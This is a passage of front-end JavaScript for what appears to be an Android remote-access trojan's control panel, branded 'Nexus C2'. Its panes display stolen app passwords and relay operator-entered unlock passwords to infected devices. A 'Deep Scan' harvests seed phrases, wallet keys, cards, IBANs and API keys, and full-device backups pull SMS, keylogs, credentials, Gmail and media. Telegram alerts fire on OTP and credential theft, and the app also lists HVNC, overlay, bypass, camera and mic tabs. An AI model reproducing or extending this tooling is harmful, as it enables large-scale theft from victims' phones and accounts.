            <b>{{ r.app || r.pkg || '?' }}</b>
            <span class="text-dim mono"> {{ r.pkg }}</span>
            <div class="text-dim" style="font-size:10px">{{ ago(r.ts) }} · {{ r.kind }}</div>
          </div>
          <input v-model="answers[r.id]" class="form-input" type="text" placeholder="Enter {{ r.kind || 'password' }}…" style="max-width:220px">
          <button class="btn btn-primary btn-xs" @click="answer(r)">Send</button>
          <button class="btn btn-ghost btn-xs" @click="cancelReq(r)">Cancel</button>
        </div>
      </div>

      <div v-if="!devId" class="empty-state" style="height:100%">
        <div class="es-icon">🔐</div><div class="es-text">Select a device to see captured passwords</div>
      </div>
      <div v-else-if="!rows.length" class="empty-state" style="height:100%">
        <div class="es-icon">🔐</div><div class="es-text">No credentials captured yet — hit “Sync from device”</div>
      </div>
      <div v-else class="nx-table-wrap">
        <table class="nx-table">
          <thead><tr><th>App</th><th>Kind</th><th>Username</th><th>Secret</th><th>Source</th><th>When</th><th></th></tr></thead>
          <tbody>
            <tr v-for="c in rows" :key="c.id">
              <td><b>{{ c.app || c.pkg || '?' }}</b><div class="text-dim mono" style="font-size:10px">{{ c.pkg }}</div></td>
              <td>{{ c.kind }}</td>
              <td>{{ c.username || '—' }}</td>
              <td>
                <span class="mono">{{ revealed[c.id] ? c.secret : '••••••••' }}</span>
                <button class="btn btn-ghost btn-xs" @click="toggle(c.id)">{{ revealed[c.id] ? 'Hide' : 'Show' }}</button>
                <button class="btn btn-ghost btn-xs" @click="copy(c.secret)">Copy</button>
              </td>
              <td class="text-dim">{{ c.source || '—' }}</td>
              <td class="text-dim">{{ ago(c.ts) }}</td>
              <td><button class="btn btn-danger btn-xs" @click="del(c)">🗑</button></td>
            </tr>
          </tbody>
        </table>
      </div>
    </div>`,
  setup() {
    const devId    = ref(S.selected || '');
    const q        = ref('');
    const rows     = ref([]);
    const pending  = ref([]);
    const answers  = reactive({});
    const revealed = reactive({});

    const devList  = computed(() => sortedDevices(''));
    const name     = id => devName(id);
    const ago      = ts => tsAgo(ts);

    async function load() {
      if (!devId.value) { rows.value = []; return; }
      try {
        const r = await api(`/api/devices/${encodeURIComponent(devId.value)}/credentials?q=${encodeURIComponent(q.value)}&limit=500`);
        rows.value = r.rows || [];
      } catch (e) { toast('Load failed: ' + e.message, 'error'); }
      try {
        pending.value = await api(`/api/unlock-requests?status=pending&dev_id=${encodeURIComponent(devId.value)}`);
      } catch {}
    }
    async function reloadAll() { revealed && Object.keys(revealed).forEach(k => delete revealed[k]); await load(); }

    function toggle(id) { revealed[id] = !revealed[id]; }
    function copy(t) { navigator.clipboard.writeText(t).then(() => toast('Copied', 'success')); }

    async function del(c) {
      if (!confirm(`Delete credential for ${c.app || c.pkg}?`)) return;
      await api(`/api/devices/${encodeURIComponent(devId.value)}/credentials/${c.id}`, 'DELETE');
      load();
    }
    async function sync() {
      await api(`/api/devices/${encodeURIComponent(devId.value)}/credentials/sync`, 'POST', {});
      toast('Sync requested from device', 'info');
      setTimeout(load, 1500);
    }
    async function answer(r) {
      const secret = (answers[r.id] || '').trim();
      if (!secret) return toast('Enter the password first', 'warn');
      await api(`/api/unlock-requests/${r.id}/answer`, 'POST', { secret });
      answers[r.id] = '';
      toast('Password sent to device', 'success');
      load();
    }
    async function cancelReq(r) {
      await api(`/api/unlock-requests/${r.id}/cancel`, 'POST', {});
      load();
    }

    function onEvent(e) {
      const m = e.detail || {};
      if (!devId.value) return;
      if ((m.id || m.dev_id) !== devId.value) return;
      load();
    }
    document.addEventListener('nx:credential', onEvent);
    document.addEventListener('nx:unlock_request', onEvent);
    document.addEventListener('nx:unlock_status', onEvent);
    onUnmounted(() => {
      document.removeEventListener('nx:credential', onEvent);
      document.removeEventListener('nx:unlock_request', onEvent);
      document.removeEventListener('nx:unlock_status', onEvent);
    });

    watch(() => S.selected, (v) => { if (v) { devId.value = v; reloadAll(); } });
    onMounted(load);

    return { devId, q, rows, pending, answers, revealed, devList, name, ago,
             load, reloadAll, toggle, copy, del, sync, answer, cancelReq };
  }
};

// ── Secrets (Deep Scan) Pane ──────────────────────────────────────────────────
const SecretsPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar">
        <span>💎 Deep Scan — Seeds · Wallets · Cards</span>
        <select v-model="devId" class="form-input" style="max-width:230px" @change="load()">
          <option value="">— select device —</option>
          <option v-for="d in devList" :key="d.id" :value="d.id">{{ name(d.id) }}{{ d.online ? ' ●' : '' }}</option>
        </select>
        <select v-model="kind" class="form-input" style="max-width:170px" @change="load()">
          <option value="">All kinds</option>
          <option v-for="k in kinds" :key="k" :value="k">{{ k }}</option>
        </select>
        <button class="btn btn-ghost btn-xs" @click="load()">🔄</button>
        <button class="btn btn-primary btn-xs" :disabled="!devId" @click="scan()">🔎 Run Deep Scan</button>
      </div>
      <div v-if="!devId" class="empty-state" style="height:100%">
        <div class="es-icon">💎</div><div class="es-text">Select a device</div>
      </div>
      <div v-else-if="!rows.length" class="empty-state" style="height:100%">
        <div class="es-icon">💎</div><div class="es-text">Nothing found yet — run a Deep Scan</div>
      </div>
      <div v-else class="nx-table-wrap">
        <table class="nx-table">
          <thead><tr><th>Kind</th><th>Value</th><th>Context</th><th>Source</th><th>When</th><th></th></tr></thead>
          <tbody>
            <tr v-for="s in rows" :key="s.id">
              <td><b>{{ s.kind }}</b></td>
              <td><span class="mono">{{ s.value }}</span>
                  <button class="btn btn-ghost btn-xs" @click="copy(s.value)">Copy</button></td>
              <td class="text-dim" style="max-width:320px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">{{ s.context || '—' }}</td>
              <td class="text-dim">{{ s.source || '—' }}</td>
              <td class="text-dim">{{ ago(s.ts) }}</td>
              <td><button class="btn btn-danger btn-xs" @click="del(s)">🗑</button></td>
            </tr>
          </tbody>
        </table>
      </div>
    </div>`,
  setup() {
    const devId = ref(S.selected || '');
    const kind  = ref('');
    const rows  = ref([]);
    const kinds = ['seed_phrase', 'wallet_private_key', 'credit_card', 'iban', 'id_number', 'password', 'api_key', 'other'];
    const devList = computed(() => sortedDevices(''));
    const name = id => devName(id);
    const ago  = ts => tsAgo(ts);

    async function load() {
      if (!devId.value) { rows.value = []; return; }
      try {
        const r = await api(`/api/devices/${encodeURIComponent(devId.value)}/secrets?kind=${encodeURIComponent(kind.value)}&limit=500`);
        rows.value = r || [];
      } catch (e) { toast('Load failed: ' + e.message, 'error'); }
    }
    async function scan() {
      await api(`/api/devices/${encodeURIComponent(devId.value)}/scan`, 'POST', { deep: true });
      toast('Deep scan started — results will stream in', 'info');
    }
    function copy(t) { navigator.clipboard.writeText(t).then(() => toast('Copied', 'success')); }
    async function del(s) {
      await api(`/api/devices/${encodeURIComponent(devId.value)}/secrets/${s.id}`, 'DELETE');
      load();
    }
    function onEvent(e) {
      const m = e.detail || {};
      if (m.id === devId.value) load();
    }
    document.addEventListener('nx:secret', onEvent);
    onUnmounted(() => document.removeEventListener('nx:secret', onEvent));
    watch(() => S.selected, v => { if (v) { devId.value = v; load(); } });
    onMounted(load);

    return { devId, kind, rows, kinds, devList, name, ago, load, scan, copy, del };
  }
};

// ── Backups Pane ──────────────────────────────────────────────────────────────
const BackupsPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar">
        <span>📦 Full Device Backup (single ZIP)</span>
        <select v-model="devId" class="form-input" style="max-width:230px" @change="load()">
          <option value="">— select device —</option>
          <option v-for="d in devList" :key="d.id" :value="d.id">{{ name(d.id) }}{{ d.online ? ' ●' : '' }}</option>
        </select>
        <button class="btn btn-ghost btn-xs" @click="load()">🔄</button>
      </div>

      <div class="nx-panel-block" style="border-bottom:1px solid var(--border,#1a1a2e)">
        <div class="nx-panel-title">New backup</div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;margin-bottom:8px">
          <input v-model="label" class="form-input" placeholder="Label (optional)" style="max-width:260px">
          <button class="btn btn-primary btn-xs" :disabled="!devId || busy" @click="start()">📦 Start Full Backup</button>
          <span v-if="busy" class="text-dim">working…</span>
        </div>
        <div style="display:flex;gap:12px;flex-wrap:wrap;font-size:11px">
          <label v-for="k in includeKeys" :key="k" style="display:flex;gap:4px;align-items:center">
            <input type="checkbox" v-model="include[k]"> {{ k }}
          </label>
        </div>
      </div>

      <div v-if="!devId" class="empty-state" style="height:100%">
        <div class="es-icon">📦</div><div class="es-text">Select a device</div>
      </div>
      <div v-else-if="!rows.length" class="empty-state" style="height:100%">
        <div class="es-icon">📦</div><div class="es-text">No backups yet</div>
      </div>
      <div v-else class="nx-table-wrap">
        <table class="nx-table">
          <thead><tr><th>Name</th><th>Status</th><th>Size</th><th>Progress</th><th>When</th><th></th></tr></thead>
          <tbody>
            <tr v-for="b in rows" :key="b.id">
              <td><b>{{ b.name || b.id.slice(0,8) }}</b><div class="text-dim" style="font-size:10px">{{ b.id.slice(0,8) }}</div></td>
              <td><span :class="['nx-status', b.status]">{{ b.status }}</span></td>
              <td>{{ b.size_h || '—' }}</td>
              <td style="min-width:120px">
                <div v-if="progressOf(b)" style="font-size:10px" class="text-dim">
                  {{ progressOf(b).stage }} {{ progressOf(b).done || 0 }}/{{ progressOf(b).total || 0 }}
                  <div class="nx-progress"><div :style="{width: pctOf(b) + '%'}"></div></div>
                </div>
                <span v-else class="text-dim">—</span>
              </td>
              <td class="text-dim">{{ ago(b.ts) }}</td>
              <td>
                <a v-if="b.status==='ready'" class="btn btn-primary btn-xs" :href="'/api/backups/' + b.id + '/download'" target="_blank">⬇ ZIP</a>
                <button class="btn btn-danger btn-xs" @click="del(b)">🗑</button>
              </td>
            </tr>
          </tbody>
        </table>
      </div>
    </div>`,
  setup() {
    const devId  = ref(S.selected || '');
    const rows   = ref([]);
    const label  = ref('');
    const busy   = ref(false);
    const includeKeys = ['sms','contacts','calls','apps','accounts','notifications','keylogs','credentials','secrets','files','media','gmail'];
    const include = reactive(Object.fromEntries(includeKeys.map(k => [k, true])));
    const devList = computed(() => sortedDevices(''));
    const name = id => devName(id);
    const ago  = ts => tsAgo(ts);

    const progressOf = b => (b.meta && b.meta.progress) || (b.meta && b.meta.device) || null;
    const pctOf = b => {
      const p = progressOf(b);
      if (!p) return 0;
      if (b.status === 'ready') return 100;
      if (p.total > 0) return Math.min(100, Math.round((p.done || 0) / p.total * 100));
      return 10;
    };

    async function load() {
      if (!devId.value) { rows.value = []; return; }
      try { rows.value = await api(`/api/backups/devices/${encodeURIComponent(devId.value)}/backups`); }
      catch (e) { toast('Load failed: ' + e.message, 'error'); }
    }
    async function start() {
      if (!devId.value) return;
      busy.value = true;
      try {
        const r = await api(`/api/backups/devices/${encodeURIComponent(devId.value)}/backups`, 'POST', {
          label: label.value || undefined,
          include: { ...include },
        });
        toast(r.delivered ? 'Backup started on device' : 'Device offline — queued', r.delivered ? 'info' : 'warn');
        setTimeout(load, 800);
      } catch (e) { toast('Start failed: ' + e.message, 'error'); }
      busy.value = false;
    }
    async function del(b) {
      if (!confirm('Delete backup ' + (b.name || b.id) + '?')) return;
      await api(`/api/backups/${b.id}`, 'DELETE');
      load();
    }
    function onEvent(e) {
      const m = e.detail || {};
      if (m.id === devId.value) load();
    }
    function onProgress(e) {
      const m = e.detail || {};
      if (m.id !== devId.value) return;
      const row = rows.value.find(x => x.id === m.backup_id);
      if (row) { row.meta = row.meta || {}; row.meta.progress = m.progress; }
    }
    document.addEventListener('nx:backup', onEvent);
    document.addEventListener('nx:backup_progress', onProgress);
    onUnmounted(() => {
      document.removeEventListener('nx:backup', onEvent);
      document.removeEventListener('nx:backup_progress', onProgress);
    });
    watch(() => S.selected, v => { if (v) { devId.value = v; load(); } });
    onMounted(load);

    return { devId, rows, label, busy, include, includeKeys, devList, name, ago,
             load, start, del, progressOf, pctOf };
  }
};

// ── Settings Pane (Telegram notifier) ────────────────────────────────────────
const SettingsPane = {
  template: `
    <div class="pane-inner" style="overflow:auto">
      <div class="pane-toolbar">
        <span>⚙️ Settings — Telegram Notifications</span>
        <button class="btn btn-ghost btn-xs" @click="load()">🔄</button>
      </div>
      <div style="padding:14px;max-width:760px">
        <div class="nx-panel-block">
          <div class="nx-panel-title">Telegram bot</div>

          <label class="nx-row"><input type="checkbox" v-model="cfg.enabled"> <b>Enable notifications</b></label>
          <label class="nx-row"><input type="checkbox" v-model="cfg.silent"> Send silently (no sound)</label>

          <div class="nx-field">
            <div class="nx-label">Bot token</div>
            <input class="form-input" v-model="cfg.token" placeholder="123456789:AA…  (from @BotFather)" autocomplete="off">
          </div>

          <div class="nx-field">
            <div class="nx-label">Chat ID</div>
            <div style="display:flex;gap:8px;flex-wrap:wrap">
              <input class="form-input" v-model="cfg.chat_id" placeholder="-1001234567890 or @channel" style="flex:1;min-width:200px">
              <button class="btn btn-ghost btn-xs" @click="discover()">🔍 Detect</button>
            </div>
            <div v-if="chats.length" style="margin-top:6px">
              <div class="text-dim" style="font-size:11px;margin-bottom:4px">Recent chats that messaged the bot — click to use:</div>
              <div v-for="c in chats" :key="c.id">
                <button class="btn btn-ghost btn-xs" @click="cfg.chat_id = c.id">
                  {{ c.title }} ({{ c.type }}) · {{ c.id }}
                </button>
              </div>
            </div>
          </div>

          <div class="nx-field">
            <div class="nx-label">Message prefix</div>
            <input class="form-input" v-model="cfg.prefix" placeholder="Nexus C2" style="max-width:260px">
          </div>
        </div>

        <div class="nx-panel-block" style="margin-top:12px">
          <div class="nx-panel-title">Notify me on</div>
          <div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(180px,1fr));gap:6px">
            <label v-for="k in eventKeys" :key="k" class="nx-row" style="margin:0">
              <input type="checkbox" v-model="cfg.events[k]"> {{ k }}
            </label>
          </div>
        </div>

        <div style="display:flex;gap:8px;margin-top:14px;flex-wrap:wrap">
          <button class="btn btn-primary btn-sm" @click="save()">💾 Save</button>
          <button class="btn btn-ghost btn-sm" @click="test()">📨 Send test message</button>
        </div>
        <div v-if="msg" class="text-dim" style="margin-top:8px">{{ msg }}</div>

        <div class="nx-panel-block" style="margin-top:18px">
          <div class="nx-panel-title">Recent delivery log</div>
          <div v-if="!log.length" class="text-dim" style="font-size:11px">No deliveries yet</div>
          <div v-for="l in log" :key="l.id" style="font-size:11px;padding:2px 0" class="mono">
            <span :class="l.ok ? 'text-green' : 'text-red'">{{ l.ok ? '✓' : '✗' }}</span>
            {{ ago(l.ts) }} · {{ l.kind }} <span v-if="l.err" class="text-dim">— {{ l.err }}</span>
          </div>
        </div>
      </div>
    </div>`,
  setup() {
    const cfg = reactive({
      enabled: false, silent: false, token: '', chat_id: '', prefix: 'Nexus C2',
      events: {},
    });
    const eventKeys = ['device_online','device_offline','otp','credential','secret','unlock_request','unlock_result','backup','sms','notification','keylog'];
    const chats = ref([]);
    const log   = ref([]);
    const msg   = ref('');

    async function load() {
      try {
        const r = await api('/api/settings/telegram');
        cfg.enabled = !!r.enabled;
        cfg.silent  = !!r.silent;
        cfg.token   = r.token || '';
        cfg.chat_id = r.chat_id || '';
        cfg.prefix  = r.prefix || 'Nexus C2';
        cfg.events  = { ...(r.events || {}) };
        log.value   = r.log || [];
      } catch (e) { msg.value = 'Load failed: ' + e.message; }
    }
    async function save() {
      try {
        await api('/api/settings/telegram', 'POST', {
          enabled: cfg.enabled, silent: cfg.silent, token: cfg.token,
          chat_id: cfg.chat_id, prefix: cfg.prefix, events: cfg.events,
        });
        msg.value = 'Saved ✓';
        toast('Telegram settings saved', 'success');
      } catch (e) { msg.value = e.message; toast(e.message, 'error'); }
    }
    async function test() {
      try {
        const r = await api('/api/settings/telegram/test', 'POST', {});
        msg.value = r.ok ? 'Test message sent ✓' : ('Failed: ' + (r.error || 'unknown'));
        toast(r.ok ? 'Test sent' : ('Failed: ' + r.error), r.ok ? 'success' : 'error');
      } catch (e) { msg.value = e.message; }
    }
    async function discover() {
      try {
        const r = await api('/api/settings/telegram/discover', 'POST', {});
        chats.value = r.chats || [];
        if (!chats.value.length) msg.value = 'No chats found — message your bot first, then press Detect again.';
      } catch (e) { msg.value = e.message; }
    }

    onMounted(load);
    return { cfg, eventKeys, chats, log, msg, load, save, test, discover, ago: tsAgo };
  }
};

// ── CSS additions for new features ─────────────────────────────────────────────
const _newCss = document.createElement('style');
_newCss.textContent = `
  .tab-toolbar {
    display:flex;align-items:center;gap:8px;padding:8px 12px;
    background:var(--bg2,#0e0e1c);border-bottom:1px solid var(--border,#1a1a2e);
    flex-shrink:0;flex-wrap:wrap;
  }
  .file-list { display:flex;flex-direction:column; }
  .file-list-header {
    display:grid;grid-template-columns:24px 1fr 80px 60px 80px;
    gap:8px;padding:4px 12px;font-size:10px;color:#555;
    border-bottom:1px solid #1a1a2e;background:#0a0a16;
  }
  .file-row {
    display:grid;grid-template-columns:24px 1fr 80px 60px 80px;
    gap:8px;padding:4px 12px;align-items:center;cursor:default;
    border-bottom:1px solid #0e0e1c;font-size:11px;transition:background .1s;
  }
  .file-row:hover { background:#0e0e1e; }
  .file-row.dir { color:#7c6af7; }
  .file-row.dir:hover { cursor:pointer; }
  .file-name { white-space:nowrap;overflow:hidden;text-overflow:ellipsis; }
  .file-size { color:#555;font-size:10px; }
  .file-path { font-size:10px;color:#555;flex:1;min-width:0;overflow:hidden;text-overflow:ellipsis;white-space:nowrap; }
  .path-seg { cursor:pointer; }
  .path-seg:hover:not(.last) { color:#aaa;text-decoration:underline; }
  .path-seg.last { color:#7c6af7; }
  .btn-success { background:#1e5c2a;border-color:#3dba7a;color:#3dba7a; }
  .btn-success:hover { background:#255f30; }

  /* ── v2.1 panes ── */
  .nx-table-wrap { overflow:auto; flex:1; padding:0 0 20px; }
  .nx-table { width:100%; border-collapse:collapse; font-size:12px; }
  .nx-table th {
    position:sticky; top:0; z-index:1; background:#0b0b18; text-align:left;
    padding:6px 10px; color:#666; font-weight:600; border-bottom:1px solid #1a1a2e;
    font-size:10px; text-transform:uppercase; letter-spacing:.05em;
  }
  .nx-table td { padding:6px 10px; border-bottom:1px solid #10101f; vertical-align:top; }
  .nx-table tr:hover td { background:#0e0e1e; }
  .nx-panel-block { padding:10px 14px; background:#0c0c19; border-bottom:1px solid #1a1a2e; }
  .nx-panel-title { font-size:11px; color:#888; text-transform:uppercase; letter-spacing:.06em; margin-bottom:8px; }
  .nx-row { display:flex; align-items:center; gap:6px; font-size:12px; margin:4px 0; cursor:pointer; }
  .nx-field { margin:10px 0; }
  .nx-label { font-size:11px; color:#777; margin-bottom:4px; }
  .nx-pending-row { display:flex; gap:8px; align-items:center; flex-wrap:wrap; padding:6px 0; border-top:1px solid #14142a; }
  .nx-progress { height:4px; background:#1a1a2e; border-radius:2px; margin-top:3px; overflow:hidden; }
  .nx-progress > div { height:100%; background:#3dba7a; transition:width .3s; }
  .nx-status { padding:1px 6px; border-radius:4px; font-size:10px; background:#1a1a2e; color:#888; }
  .nx-status.ready { background:#123a24; color:#3dba7a; }
  .nx-status.uploading, .nx-status.pending { background:#3a2e12; color:#e0b64d; }
  .nx-status.error { background:#3a1212; color:#e05d5d; }
  .nx-pane-inner { display:flex; flex-direction:column; height:100%; }
`;
document.head.appendChild(_newCss);

// ═══════════════════════════════════════════════════════════════════════════
//  ROOT APP
// ═══════════════════════════════════════════════════════════════════════════
const App = createApp({
  template: `
    <div class="overlay" v-if="sidebarOpen" @click="S.sidebarOpen=false"></div>
    <Sidebar />
    <div class="main">
      <Header />
      <div class="content">
        <DevicesPane    v-show="pane==='devices'"    />
        <HVNCPane       v-show="pane==='hvnc'"       />
        <OTPPane        v-show="pane==='otp'"        />
        <FeedPane       v-show="pane==='feed'"       />
        <KeylogsPane    v-show="pane==='keylogs'"    />
        <DetectionsPane v-show="pane==='detections'" />
        <OverlaysPane   v-show="pane==='overlays'"   />
        <BypassPane     v-show="pane==='bypass'"     />
        <PasswordsPane  v-show="pane==='passwords'"  />
        <SecretsPane    v-show="pane==='secrets'"    />
        <BackupsPane    v-show="pane==='backups'"    />
        <SettingsPane   v-show="pane==='settings'"   />
      </div>
    </div>
    <Modal />
    <ToastContainer />`,
  setup() {
    const pane        = computed(() => S.activePane);
    const sidebarOpen = computed(() => S.sidebarOpen);
    onMounted(() => initWS());
    return { S, pane, sidebarOpen };
  },
  components: {
    Sidebar, Header, Modal, ToastContainer,
    DevicesPane, HVNCPane, OTPPane, FeedPane,
    KeylogsPane, DetectionsPane, OverlaysPane, BypassPane,
    PasswordsPane, SecretsPane, BackupsPane, SettingsPane,
  }
});

// Register all device-tab components globally
const _compNames = [
  'InfoTab','CmdTab','KeylogTab','SmsTab','CallsTab','ContactsTab',
  'AppsTab','AccountsTab','LocationTab','FilesTab','NotifTab','SsTab','CameraTab','MicTab','LyTab'
];
const _comps = [
  InfoTab, CmdTab, KeylogTab, SmsTab, CallsTab, ContactsTab,
  AppsTab, AccountsTab, LocationTab, FilesTab, NotifTab, SsTab, CameraTab, MicTab, LyTab
];
_comps.forEach((comp, i) => App.component(_compNames[i], comp));
App.component('DeviceList',   DeviceList);
App.component('DeviceDetail', DeviceDetail);

App.mount('#app');

// ── LyTab toolbar CSS (injected at runtime) ───────────────────────────────────
(function() {
  const s = document.createElement('style');
  s.textContent = `.ly-toolbar{display:flex;align-items:center;gap:6px;padding:4px 8px;height:34px;background:var(--bg-1,#0d0d1a);border-bottom:1px solid var(--border,#1e1e3a);flex-shrink:0;position:absolute;top:0;left:0;right:0;z-index:1;}`;
  document.head.appendChild(s);
})();
